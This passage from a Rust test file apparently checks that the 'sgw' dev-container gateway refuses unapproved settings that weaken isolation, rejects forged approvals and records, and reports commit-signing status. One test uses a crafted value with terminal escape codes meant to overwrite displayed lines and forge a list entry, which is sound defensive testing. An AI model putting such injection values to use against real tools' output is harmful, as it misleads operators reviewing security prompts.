            c.env("FAKE_KEYCHAIN_LOCKED", "1");
        }
        text(&c.output().unwrap()).1
    };
    let stderr = check(false);
    assert!(!stderr.contains("sgw has no record"), "{stderr}");
    assert!(!stderr.contains("does not hold"), "{stderr}");
    let stderr = check(true);
    assert!(
        stderr.contains("sgw's record of this project on this host could not be checked: the macOS Keychain did not give sgw"),
        "{stderr}"
    );
    assert!(!stderr.contains("does not hold"), "{stderr}");
    assert!(!stderr.contains("sgw has no record"), "{stderr}");
    // #807: init writing a new .env over a record the Keychain cannot check stops before it
    // writes anything
    std::fs::remove_file(dir.join(".devcontainer/.env")).unwrap();
    let mut c = sgw(&f, &["init", "--force", dir.to_str().unwrap()]);
    in_keychain(&mut c).env("FAKE_KEYCHAIN_LOCKED", "1");
    let out = c.output().unwrap();
    let stderr = text(&out).1;
    assert!(!out.status.success(), "{stderr}");
    assert!(
        stderr.contains("the macOS Keychain did not give sgw"),
        "{stderr}"
    );
    assert!(!dir.join(".devcontainer/.env").exists());
}

#[test]
fn an_approval_on_another_volume_than_sgws_is_not_one() {
    // compose.local.yml puts the gateway's /data on other-data, which holds an approval of
    // exactly these settings: sgw reads the baseline's volume, finds none, and asks
    let f = fixture();
    let full = approved_hash(&f, "unsafe-b.json");
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "unsafe-b.json")
        .env("FAKE_APPROVALS_ON", "other-data")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("  + sekimore-gw volumes {\"definition\":{\"name\":\"other-data\"}"),
        "{stderr}"
    );
    assert!(
        stderr.contains(&format!("--approve {}", &full[..24])),
        "{stderr}"
    );
    let log = log(&f);
    assert!(!log.contains("-v other-data:/data"), "{log}");
    assert!(oneshot_line(&log, "list")
        .unwrap()
        .contains(" -v gateway-data-sgw-sample:/data "));
    assert!(!log.contains(" up -d"), "{log}");
}

#[test]
fn a_wrong_approve_is_refused_with_the_current_hash() {
    let f = fixture();
    let out = unsafe_cmd(
        &f,
        &["recreate", "--no-unlock", "--approve", "0123456789ab"],
        "unsafe-a.json",
    )
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("--approve 0123456789ab is not these settings: their hash is "),
        "{stderr}"
    );
    // the short form shown (12 digits), even when right, is not enough to approve
    let full = approve_hash(&stderr[stderr.find("Approve them with:").expect(&stderr)..]);
    assert_eq!(full.len(), 24, "{stderr}");
    let out = unsafe_cmd(
        &f,
        &["recreate", "--no-unlock", "--approve", &full[..12]],
        "unsafe-a.json",
    )
    .output()
    .unwrap();
    assert_eq!(out.status.code(), Some(1), "{}", text(&out).1);
    assert!(
        text(&out)
            .1
            .contains(&format!("--approve {} is not these settings", &full[..12])),
        "{}",
        text(&out).1
    );
    // the line to approve them names the command without the wrong hash
    assert!(
        stderr.contains("Approve them with: sgw recreate --no-unlock --approve "),
        "{stderr}"
    );
    assert!(!stderr.contains("0123456789ab --approve"), "{stderr}");
    let log = log(&f);
    assert!(oneshot_line(&log, "add").is_none(), "{log}");
    assert!(!log.contains(" up -d"), "{log}");
}

#[test]
fn restart_with_unsafe_settings_refuses_too() {
    let f = fixture();
    let out = unsafe_cmd(&f, &["--no-tty", "restart"], "unsafe-a.json")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("Approve them with: sgw --no-tty restart --approve "),
        "{stderr}"
    );
    assert!(!log(&f).contains("restart cid123"));
    let h = approve_hash(&stderr);
    let f = fixture();
    let out = unsafe_cmd(&f, &["restart", "--approve", &h], "unsafe-a.json")
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    assert!(log(&f).contains("restart cid123"));
}

#[test]
fn nothing_unsafe_says_nothing_and_asks_nothing() {
    let f = fixture();
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .env("FAKE_BASELINE_JSON", compose_fixture("baseline.json"))
        .env("FAKE_COMPOSE_JSON", compose_fixture("baseline.json"))
        .env("FAKE_PER_SERVICE", "1")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        !stdout.contains("weaken") && !stderr.contains("weaken"),
        "{stdout}{stderr}"
    );
    let log = log(&f);
    // no question, so the approvals are not read; what was seen is written
    assert!(oneshot_line(&log, "list").is_none(), "{log}");
    assert!(oneshot_line(&log, "observe").is_some(), "{log}");
    assert!(log.contains(" up -d --force-recreate"), "{log}");
}

#[test]
fn an_approval_that_cannot_be_recorded_is_said_and_the_command_goes_on() {
    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "unsafe-a.json")
        .output()
        .unwrap();
    let h = approve_hash(&text(&out).1);
    // a gateway image from before the approvals: nothing can be read or recorded
    let f = fixture();
    let out = unsafe_cmd(
        &f,
        &["recreate", "--no-unlock", "--approve", &h],
        "unsafe-a.json",
    )
    .env("FAKE_NO_APPROVALS", "1")
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stderr.contains(
            "The gateway (0.3.2-beta.6) cannot store approvals: they are asked at every run until the gateway is updated (sgw update --apply)"
        ),
        "{stderr}"
    );
    assert!(!stderr.contains("could not be read"), "{stderr}");
    assert!(
        stderr.contains("for this run only: not recorded, so the next run asks again"),
        "{stderr}"
    );
    assert!(log(&f).contains(" up -d --force-recreate"));
    // and without --approve and a terminal: asked, never let through
    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "unsafe-a.json")
        .env("FAKE_NO_APPROVALS", "1")
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(1), "{}", text(&out).1);
    assert!(!log(&f).contains(" up -d"), "{}", log(&f));

    // no data volume yet: none is created by asking
    let f = fixture();
    let out = unsafe_cmd(
        &f,
        &["recreate", "--no-unlock", "--approve", &h],
        "unsafe-a.json",
    )
    .env("FAKE_NO_VOLUME", "1")
    .output()
    .unwrap();
    let (_, stderr) = text(&out);
    assert!(out.status.success(), "{stderr}");
    assert!(
        stderr.contains("the gateway's data volume gateway-data-sgw-sample is not there yet"),
        "{stderr}"
    );
    assert!(!log(&f).contains("run --rm"), "{}", log(&f));
    // #899: only update --apply makes it, for the next start
    assert!(!log(&f).contains("volume create"), "{}", log(&f));
}

#[test]
fn settings_that_change_while_the_gateway_is_recreated_are_said_loudly() {
    let f = fixture();
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .env("FAKE_BASELINE_JSON", compose_fixture("baseline.json"))
        .env("FAKE_COMPOSE_JSON", compose_fixture("baseline.json"))
        .env("FAKE_PER_SERVICE", "1")
        .env("FAKE_COMPOSE_JSON_LATER", compose_fixture("unsafe-a.json"))
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("WARNING: the compose settings changed while sgw recreate ran"),
        "{stderr}"
    );
    assert!(stderr.contains("  + dev networks internet"), "{stderr}");
    assert!(stdout.contains("recreated: sekimore-gw"), "{stdout}");
}

#[test]
fn update_apply_checks_what_the_next_start_uses_before_writing() {
    let f = fixture();
    let dir = f._tmp.path().join("upd");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    // something to write: post-create.sh as an older sgw wrote it
    let post_create = dir.join(".devcontainer/scripts/post-create.sh");
    let older = "#!/bin/sh\n# post-create of an older version\n";
    std::fs::write(&post_create, older).unwrap();
    record(&dir, ".devcontainer/scripts/post-create.sh", &sha(older));
    let run = |extra: &[&str]| {
        let mut args = vec!["update", "--apply", "--offline", "--yes"];
        args.extend_from_slice(extra);
        unsafe_cmd(&f, &args, "unsafe-a.json")
            .current_dir(&dir)
            .env("FAKE_WD", dir.join(".devcontainer"))
            .output()
            .unwrap()
    };
    let out = run(&[]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("Approve them with: sgw update --apply --offline --yes --approve "),
        "{stderr}"
    );
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert_eq!(std::fs::read_to_string(&post_create).unwrap(), older);
    // what was read: sgw's files as this run would write them, and the project's own
    let log = log(&f);
    let next = log
        .lines()
        .find(|l| l.contains("/.sgw-next.docker-compose.yml"))
        .expect(&log);
    assert!(
        next.starts_with("compose --profile * -p upd_devcontainer ")
            && next.contains("/.sgw-next.docker-compose.relay.yml -f ")
            && next.ends_with("/.devcontainer/compose.local.yml config --format json"),
        "{next}"
    );

    let h = approve_hash(&stderr);
    let out = run(&["--approve", &h]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert_ne!(std::fs::read_to_string(&post_create).unwrap(), older);
    assert!(oneshot_line(&crate::log(&f), "add").is_some());
}

#[test]
fn approve_belongs_to_update_apply() {
    let f = fixture();
    let out = sgw(&f, &["update", "--approve", "0123456789ab"])
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(2));
    assert!(text(&out).1.contains("--apply"), "{}", text(&out).1);
}

#[test]
fn verify_fails_on_unapproved_settings_and_warns_on_approved_ones() {
    let item = "compose: settings that weaken isolation are approved on the host (#741)";
    let f = fixture();
    let out = unsafe_cmd(&f, &["verify"], "unsafe-a.json")
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    assert!(stdout.contains(&format!("== {item}")), "{stdout}");
    assert!(
        stdout.contains("  + sekimore-gw ports {\"mode\":\"ingress\",\"protocol\":\"tcp\",\"published\":\"8090\""),
        "{stdout}"
    );
    assert!(
        stdout.contains(
            "❌ FAIL: not approved on this host — approve them with: sgw recreate --approve "
        ),
        "{stdout}"
    );
    // approved: a warning that lists them
    approved_hash(&f, "unsafe-a.json");
    let out = unsafe_cmd(&f, &["verify"], "unsafe-a.json")
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert!(
        stdout.contains("WARN: approved on this host: the settings above weaken isolation"),
        "{stdout}"
    );
    assert!(
        stdout.contains("  + sekimore-gw cap_add \"SYS_PTRACE\""),
        "{stdout}"
    );
    assert!(!stdout.contains("not approved on this host"), "{stdout}");
    // nothing unsafe: one line
    let f = fixture();
    let out = sgw(&f, &["verify"]).output().unwrap();
    assert!(
        text(&out).0.contains(&format!("OK   {item}")),
        "{}",
        text(&out).0
    );
}

/// #785: compose.local.yml publishes the Web UI on the loopback with another host port
/// (`127.0.0.1:8090:8080`, with `!override`): nothing is asked and verify is OK. On 0.0.0.0, or
/// with no host address (`8090:8080`), it is asked. The fixtures are real `docker compose config`.
#[test]
fn the_web_ui_on_the_loopback_with_another_port_is_not_asked_and_wider_is() {
    let item = "compose: settings that weaken isolation are approved on the host (#741)";
    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "port-loopback.json")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(!stderr.contains("weaken isolation"), "{stderr}");
    assert!(!stdout.contains("weaken isolation"), "{stdout}");
    let ran = log(&f);
    assert!(ran.contains(" up -d"), "{ran}");
    assert!(oneshot_line(&ran, "add").is_none(), "{ran}");
    fresh_log(&f);
    let out = unsafe_cmd(&f, &["verify"], "port-loopback.json")
        // docker reports the Web UI where compose.local.yml put it
        .env("FAKE_PORT", "127.0.0.1:8090\\n")
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert!(stdout.contains(&format!("OK   {item}")), "{stdout}");
    assert!(!stdout.contains("WARN: approved on this host"), "{stdout}");
    assert!(!stdout.contains("beyond this host's loopback"), "{stdout}");
    for (merged, line) in [
        (
            "port-any.json",
            "  + sekimore-gw ports {\"host_ip\":\"0.0.0.0\",\"mode\":\"ingress\",\"protocol\":\"tcp\",\"published\":\"8090\",\"target\":8080}\n",
        ),
        (
            "port-bare.json",
            "  + sekimore-gw ports {\"mode\":\"ingress\",\"protocol\":\"tcp\",\"published\":\"8090\",\"target\":8080}\n",
        ),
    ] {
        let f = fixture();
        let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], merged)
            .output()
            .unwrap();
        let (stdout, stderr) = text(&out);
        assert_eq!(out.status.code(), Some(1), "{merged}: {stdout}{stderr}");
        assert!(stderr.contains(line), "{merged}: {stderr}");
        assert!(
            stderr.contains("Nothing was done. Approve them with: sgw recreate --no-unlock --approve "),
            "{merged}: {stderr}"
        );
        assert!(!log(&f).contains(" up -d"), "{merged}: {}", log(&f));
    }
}

/// #741 decision 1: a row in the gateway's database is an approval only with the host's
/// signature for this project. dev can write the database (a Rebuild runs compose.local.yml
/// without sgw) and can compute the hash, but not the signature.
#[test]
fn a_row_without_the_hosts_signature_for_this_project_is_no_approval() {
    // another project on this host, which approved exactly these settings
    let other = fixture();
    let full = approved_hash(&other, "unsafe-a.json");
    let theirs = std::fs::read_to_string(format!("{}.approved", other.log.display())).unwrap();
    let f = fixture();
    // this host's key, so only the project differs
    let key_dir = f._tmp.path().join("host-config/sgw");
    std::fs::create_dir_all(&key_dir).unwrap();
    std::fs::copy(
        other._tmp.path().join("host-config/sgw/approvals.key"),
        key_dir.join("approvals.key"),
    )
    .unwrap();
    for rows in [
        format!("[{{\"hash\":\"{full}\"}}]"),
        format!("[{{\"hash\":\"{full}\",\"mac\":\"{}\"}}]", "0".repeat(64)),
        format!("[{}]", theirs.trim()),
    ] {
        fresh_log(&f);
        let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "unsafe-a.json")
            .env("FAKE_APPROVALS", &rows)
            .output()
            .unwrap();
        let (stdout, stderr) = text(&out);
        assert_eq!(out.status.code(), Some(1), "{rows}: {stdout}{stderr}");
        assert!(
            stderr.contains(&format!("--approve {}", &full[..24])),
            "{stderr}"
        );
        assert!(!stdout.contains("approved ("), "{stdout}");
        assert!(!log(&f).contains(" up -d"), "{}", log(&f));
    }
    // verify says the same
    fresh_log(&f);
    let out = unsafe_cmd(&f, &["verify"], "unsafe-a.json")
        .env("FAKE_APPROVALS", format!("[{}]", theirs.trim()))
        .output()
        .unwrap();
    assert!(
        text(&out).0.contains("FAIL: not approved on this host"),
        "{}",
        text(&out).0
    );
    // an approval that is not found signed afterwards is not said to be recorded
    let g = fixture();
    let out = unsafe_cmd(
        &g,
        &["recreate", "--no-unlock", "--approve", &full[..24]],
        "unsafe-a.json",
    )
    .env("FAKE_ADD_LOST", "1")
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(
        !stdout.contains("recorded in the gateway's data volume"),
        "{stdout}"
    );
    assert!(
        stderr.contains("no approval signed by this host is found there afterwards"),
        "{stderr}"
    );
}

/// #741: what runs is checked against the files: a container Compose did not make from them as
/// they are now (a Rebuild with a compose.local.yml put back since) fails verify.
#[test]
fn verify_fails_when_a_running_container_was_not_made_from_these_files() {
    let item = "compose: settings that weaken isolation are approved on the host (#741)";
    let f = fixture();
    let same = sgw(&f, &["verify"])
        .env("FAKE_CONFIG_HASHES", "sekimore-gw aaa\ndev bbb\n")
        .env("FAKE_RUNNING_HASHES", "sekimore-gw\taaa\ndev\tbbb\n")
        .output()
        .unwrap();
    assert!(
        text(&same).0.contains(&format!("OK   {item}")),
        "{}",
        text(&same).0
    );
    let f = fixture();
    let out = sgw(&f, &["verify"])
        .env("FAKE_CONFIG_HASHES", "sekimore-gw aaa\ndev bbb\n")
        .env(
            "FAKE_RUNNING_HASHES",
            "sekimore-gw\taaa\ndev\tccc\nextra\tddd\n",
        )
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    assert!(
        stdout.contains(
            "FAIL: running, but not made from the compose files as they are now: dev, extra"
        ),
        "{stdout}"
    );
    assert!(log(&f).contains("config --hash *"), "{}", log(&f));
    // dev, made by Dev Containers with a file of its own: read with its own files
    let f = fixture();
    let out = sgw(&f, &["verify"])
        .env("FAKE_CONFIG_HASHES", "sekimore-gw aaa\ndev bbb\n")
        .env("FAKE_CONFIG_HASHES_OVERRIDE", "sekimore-gw aaa\ndev own\n")
        .env(
            "FAKE_RUNNING_HASHES",
            "sekimore-gw\taaa\t\t\t\ndev\town\t/p/docker-compose.yml,/p/override.yml\t/p\t\n",
        )
        .output()
        .unwrap();
    assert!(
        text(&out).0.contains(&format!("OK   {item}")),
        "{}",
        text(&out).0
    );
    assert!(
        log(&f).contains("-f /p/docker-compose.yml -f /p/override.yml config --hash *"),
        "{}",
        log(&f)
    );
    // its files gone: what runs cannot be told
    let f = fixture();
    let out = sgw(&f, &["verify"])
        .env("FAKE_CONFIG_HASHES", "sekimore-gw aaa\n")
        .env(
            "FAKE_RUNNING_HASHES",
            "sekimore-gw\taaa\t\t\t\ndev\tx\t/p/gone.yml\t/p\t\n",
        )
        .output()
        .unwrap();
    assert!(
        text(&out)
            .0
            .contains("as they are now: dev (its compose files cannot be read now)"),
        "{}",
        text(&out).0
    );
}

/// #741 decision 2: an env file of the host's, outside the project, is asked about; Compose
/// leaves it out of the resolved configuration, so it is read unresolved.
#[test]
fn an_env_file_outside_the_project_is_asked_about() {
    let f = fixture();
    let unresolved =
        r#"{"services":{"dev":{"env_file":[{"path":"/elsewhere/.env","required":true}]}}}"#;
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_UNRESOLVED_JSON", unresolved)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("  + dev env_file /elsewhere/.env\n"),
        "{stderr}"
    );
    assert!(
        log(&f).contains("config --format json --no-env-resolution"),
        "{}",
        log(&f)
    );
    // inside the project: not a question
    let f = fixture();
    let inside = unresolved.replace("/elsewhere", &f.project.display().to_string());
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_UNRESOLVED_JSON", inside)
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
}

/// #741: a value with control characters is shown escaped: it cannot move the cursor over the
/// lines above it or make a line of its own.
#[test]
fn a_control_character_in_a_setting_is_shown_escaped() {
    let mut cfg: serde_json::Value =
        serde_json::from_str(&compose_fixture("baseline.json")).unwrap();
    cfg["services"]["sekimore-gw"]["environment"]["SEKIMORE_X"] =
        serde_json::Value::String("ok\u{1b}[2A\u{1b}[J\n- fake".into());
    // printf %b in the fake would read the JSON's backslashes: doubled
    let json = cfg.to_string().replace('\\', "\\\\");
    let f = fixture();
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .env("FAKE_BASELINE_JSON", compose_fixture("baseline.json"))
        .env("FAKE_COMPOSE_JSON", json)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(r"  + sekimore-gw environment SEKIMORE_X=ok\u{1b}[2A\u{1b}[J\u{a}- fake"),
        "{stderr}"
    );
    assert!(!stderr.contains('\u{1b}'), "{stderr:?}");
    assert!(!stderr.lines().any(|l| l == "- fake"), "{stderr}");
}

/// #741 decision 1: sgw's own files are read with no variable of the project's `.env` but the id
/// the volumes are named by, and that id is the one the host first saw: `.env`, which dev can
/// write, does not choose the gateway's volume afterwards.
#[test]
fn the_baseline_is_read_without_the_projects_env_and_keeps_the_first_id() {
    let f = fixture();
    let env = f.project.join(".devcontainer/.env");
    std::fs::write(
        &env,
        "DEVCONTAINER_ID=first\nSEKIMORE_AGENT_SOCK=/home/someone/.ssh/agent.sock\n",
    )
    .unwrap();
    let run = || {
        fresh_log(&f);
        sgw(&f, &["recreate", "--no-unlock"]).output().unwrap();
        log(&f)
    };
    let first = run();
    assert!(
        first.contains("BASEENV: DEVCONTAINER_ID=first \n"),
        "{first}"
    );
    assert!(!first.contains("SEKIMORE_AGENT_SOCK"), "{first}");
    std::fs::write(&env, "DEVCONTAINER_ID=second\n").unwrap();
    let again = run();
    assert!(
        again.contains("BASEENV: DEVCONTAINER_ID=first \n"),
        "{again}"
    );
    // the record is the host's: in sgw's directory there, not in the project
    let records = f._tmp.path().join("host-config/sgw/projects");
    assert_eq!(std::fs::read_dir(&records).unwrap().count(), 1);
    // a record not signed with the host's key is not believed: the id is read again
    let rec = std::fs::read_dir(&records)
        .unwrap()
        .next()
        .unwrap()
        .unwrap()
        .path();
    let text = std::fs::read_to_string(&rec)
        .unwrap()
        .replace("\"first\"", "\"forged\"");
    std::fs::write(&rec, text).unwrap();
    let forged = run();
    assert!(!forged.contains("DEVCONTAINER_ID=forged"), "{forged}");
}

/// No gateway running: the command fails as it did before the check, not as an unreadable
/// compose.
#[test]
fn without_a_running_gateway_the_check_is_not_what_fails() {
    for cmd in [&["recreate"][..], &["restart"]] {
        let f = fixture();
        let out = unsafe_cmd(&f, cmd, "unsafe-a.json")
            .env("FAKE_WD", "/elsewhere/.devcontainer")
            .output()
            .unwrap();
        let (stdout, stderr) = text(&out);
        assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
        assert!(stderr.contains("sgw: no running container"), "{stderr}");
        assert!(!stderr.contains("docker compose config"), "{stderr}");
        assert!(!log(&f).contains("config --format json"), "{}", log(&f));
    }
}

/// #756: dev's git config as `sgw-agent setup` leaves it, under `home/` for FAKE_GIT_HOME: signing
/// off, or on with `signing.pub` and no signing socket in the env file.
fn git_home(signing: bool) -> tempfile::TempDir {
    let t = tempfile::tempdir().unwrap();
    let home = t.path().join("home");
    let keydir = home.join(".ssh/sekimore");
    std::fs::create_dir_all(&keydir).unwrap();
    let key = keydir.join("signing.pub");
    std::fs::write(
        &key,
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHOSTKEY operator signing key\n",
    )
    .unwrap();
    let (gpgsign, signingkey) = if signing {
        ("true", key.display().to_string())
    } else {
        ("false", String::new())
    };
    std::fs::write(
        home.join(".gitconfig"),
        format!(
            "[gpg]\n\tformat = ssh\n[user]\n\tsigningkey = {signingkey}\n[commit]\n\tgpgsign = {gpgsign}\n[tag]\n\tgpgsign = {gpgsign}\n"
        ),
    )
    .unwrap();
    std::fs::write(t.path().join("env"), "SEKIMORE_IP=10.0.0.2\n").unwrap();
    t
}

/// #756: no host key in use is never OK. Off is a note that names the fix on the host; a key
/// git still signs with while the gateway offers no socket is a warning.
#[test]
fn verify_says_commit_signing_is_not_configured_without_a_host_key() {
    let f = fixture();
    let off = git_home(false);
    let out = sgw(&f, &["verify"])
        .env("FAKE_GIT_HOME", off.path())
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert!(
        stdout.lines().any(|l| l.starts_with("note dev: git signs with the key it is meant to")
            && l.ends_with(": commit signing: not configured — on the host, set relay.signing_key in config.yml, ssh-add that key, sgw recreate, then Rebuild Container")),
        "{stdout}"
    );
    assert!(!stdout.contains("OK   dev: git signs"), "{stdout}");

    let on = git_home(true);
    let out = sgw(&f, &["verify"])
        .env("FAKE_GIT_HOME", on.path())
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    let key = on.path().join("home/.ssh/sekimore/signing.pub");
    assert!(
        stdout.contains(&format!(
            "WARN: commit signing: not configured — git signs with {}, and the gateway offers dev no signing socket. On the host: set relay.signing_key in config.yml and ssh-add that key, or sgw refresh to turn signing off",
            key.display()
        )),
        "{stdout}"
    );
    assert!(!stdout.contains("OK   dev: git signs"), "{stdout}");

    // #859: with a per-person fingerprint in config.yml, both name the value, not the config
    std::fs::create_dir_all(f.project.join(".devcontainer/config")).unwrap();
    std::fs::write(
        f.project.join(".devcontainer/config/config.yml"),
        "relay:\n  signing_key:\n    fingerprint: \"{signing_key}\"\n",
    )
    .unwrap();
    let out = sgw(&f, &["verify"])
        .env("FAKE_GIT_HOME", off.path())
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert!(
        stdout.lines().any(|l| l.starts_with("note dev: git signs with the key it is meant to")
            && l.ends_with(": commit signing: not configured — on the host, sgw var set signing_key (the SHA256:… of your signing key) and ssh-add that key, then sgw refresh")),
        "{stdout}"
    );
    let out = sgw(&f, &["verify"])
        .env("FAKE_GIT_HOME", on.path())
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert!(
        stdout.contains("and the gateway offers dev no signing socket. On the host: sgw var set signing_key and ssh-add that key, then sgw refresh. Until the key is there, sgw refresh turns signing off"),
        "{stdout}"
    );
    assert!(
        !stdout.contains("relay.signing_key in config.yml"),
        "{stdout}"
    );
}

/// #756: `sgw signing-key` prints the key dev signs with, or says there is none and fails.
#[test]
fn signing_key_prints_the_key_in_use_or_says_signing_is_not_configured() {
    let f = fixture();
    let on = git_home(true);
    let out = sgw(&f, &["signing-key"])
        .env("FAKE_GIT_HOME", on.path())
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert_eq!(
        stdout,
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHOSTKEY operator signing key\n"
    );

    let off = git_home(false);
    let out = sgw(&f, &["signing-key"])
        .env("FAKE_GIT_HOME", off.path())
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert_eq!(stdout, "");
    assert!(
        stderr.contains("commit signing: not configured — on the host, set relay.signing_key"),
        "{stderr}"
    );

    // #859: with a per-person fingerprint in config.yml, the value is what is missing
    std::fs::create_dir_all(f.project.join(".devcontainer/config")).unwrap();
    std::fs::write(
        f.project.join(".devcontainer/config/config.yml"),
        "relay:\n  signing_key:\n    fingerprint: \"{signing_key}\"\n",
    )
    .unwrap();
    let out = sgw(&f, &["signing-key"])
        .env("FAKE_GIT_HOME", off.path())
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("commit signing: not configured — on the host, sgw var set signing_key (the SHA256:… of your signing key) and ssh-add that key, then sgw refresh"),
        "{stderr}"
    );
    assert!(
        !stderr.contains("relay.signing_key in config.yml"),
        "{stderr}"
    );
}

/// #760: what dev has at the key's path is read as data, and only so much of it: a file root in
/// dev made huge is refused, not loaded.
#[test]
fn a_huge_file_at_devs_key_path_is_refused() {
    let f = fixture();
    let r = dev_root(&f);
    std::fs::write(
        r.join("home/.ssh/sekimore/id_ed25519"),
        vec![b'A'; 2 * 1024 * 1024],
    )
    .unwrap();
    let out = sgw(&f, &["verify"])
        .env("FAKE_FULL", "1")
        .env("FAKE_DEV_ROOT", &r)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    assert!(
        stdout.lines().any(|l| l
            == "❌ FAIL: /home/vscode/.ssh/sekimore/id_ed25519 in the container is larger than 1048576 bytes"),
        "{stdout}"
    );
    assert!(
        stdout
            .lines()
            .any(|l| l == "OK   dev: relay token (sekimore whoami) [dev.relay.api]"),
        "{stdout}"
    );
}

/// The spec's swap case: the running gateway (as a Rebuild left it) has its /data on another
/// volume than sgw's files name. The approvals are not read at all, though the volume sgw's files
/// name would answer the hash.
#[test]
fn a_running_gateway_on_another_data_volume_is_asked_again() {
    let f = fixture();
    let full = approved_hash(&f, "unsafe-a.json");
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "unsafe-a.json")
        .env("FAKE_DATA_VOLUME", "other-data")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(
            "could not be read, so they are asked again: the running gateway's /data is \
             other-data, not gateway-data-sgw-sample as sgw's own files say"
        ),
        "{stderr}"
    );
    assert!(
        stderr.contains(&format!("--approve {}", &full[..24])),
        "{stderr}"
    );
    let log = log(&f);
    assert!(oneshot_line(&log, "list").is_none(), "{log}");
    assert!(!log.contains(" up -d"), "{log}");
}

/// #741 (review): dev, made by Dev Containers, may have been made with a file the gateway was
/// not (a Rebuild with one added to devcontainer.json). Its settings are checked too.
#[test]
fn a_file_only_dev_was_made_with_is_checked() {
    let f = fixture();
    let extra = f.project.join(".devcontainer/dev-extra.yml");
    std::fs::write(&extra, "services: {}\n").unwrap();
    // Dev Containers' own, outside the project (with the same name, so the fake would answer)
    let generated = f._tmp.path().join("generated/dev-extra.yml");
    std::fs::create_dir_all(generated.parent().unwrap()).unwrap();
    std::fs::write(&generated, "services: {}\n").unwrap();
    let running = |file: &Path| {
        format!(
            "sekimore-gw\taaa\t\t\t\ndev\tbbb\t{},{}\t/p\t\n",
            "/p/docker-compose.yml",
            file.display()
        )
    };
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_RUNNING_HASHES", running(&generated))
        .env("FAKE_CONFIG_HASHES", "sekimore-gw aaa\n")
        .env("FAKE_COMPOSE_JSON_EXTRA", compose_fixture("unsafe-a.json"))
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    // read for its config hash (what runs), never for the settings
    assert!(
        !log(&f)
            .lines()
            .any(|l| l.contains(&generated.display().to_string())
                && l.contains("config --format json")),
        "{}",
        log(&f)
    );
    fresh_log(&f);
    // without the file: sgw's own settings, nothing to ask
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    fresh_log(&f);
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
